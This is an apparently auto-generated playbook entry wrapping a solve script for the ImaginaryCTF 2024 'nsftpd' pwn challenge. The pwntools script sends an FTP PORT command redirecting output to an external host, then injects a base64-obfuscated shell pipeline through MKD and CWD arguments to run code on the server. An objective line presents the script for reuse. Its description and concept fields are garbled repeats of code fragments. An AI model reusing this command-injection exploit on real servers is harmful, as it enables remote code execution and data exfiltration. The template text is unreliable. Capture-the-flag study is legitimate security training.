# challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-94E2E6B7ADC5685E`
> Repository: ImaginaryCTF/ImaginaryCTF-2024-Challenges
> Original path: Pwn/nsftpd/challenge/solve.py
> Source: https://github.com/ImaginaryCTF/ImaginaryCTF-2024-Challenges/blob/21ea0e040638b953f5cc0efca1d900024899a7bc/Pwn/nsftpd/challenge/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** ImaginaryCTF 2024 Challenges
**Difficulty:** 

## Description

conn = remote("localhost", 1337) listen on an external server

## Concept

conn = remote("localhost", 1337) listen on an external server

## Objective

Use the documented challenge script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- challenge
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

conn = remote("localhost", 1337) listen on an external server

**Expected:** The script's inputs and assumptions match the target.

### exploitation: challenge

Run the documented challenge script with challenge-specific values.

```python
from pwn import *

#conn = remote("localhost", 1337)
conn = remote('nsftpd-e7458576c4110b20.d.imaginaryctf.org', 8443, ssl=True)

# listen on an external server
conn.sendline(b"PORT 192,9,137,137,164,58")
conn.sendline(b"MKD |echo L2dldGZsYWc=|base64 -d|bash")
conn.sendline(b"CWD |echo L2dldGZsYWc=|base64 -d|bash")
conn.sendline(b"LIST")

conn.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `ImaginaryCTF/ImaginaryCTF-2024-Challenges`
- Path: `Pwn/nsftpd/challenge/solve.py`
- Commit: `21ea0e040638b953f5cc0efca1d900024899a7bc`
- URL: https://github.com/ImaginaryCTF/ImaginaryCTF-2024-Challenges/blob/21ea0e040638b953f5cc0efca1d900024899a7bc/Pwn/nsftpd/challenge/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
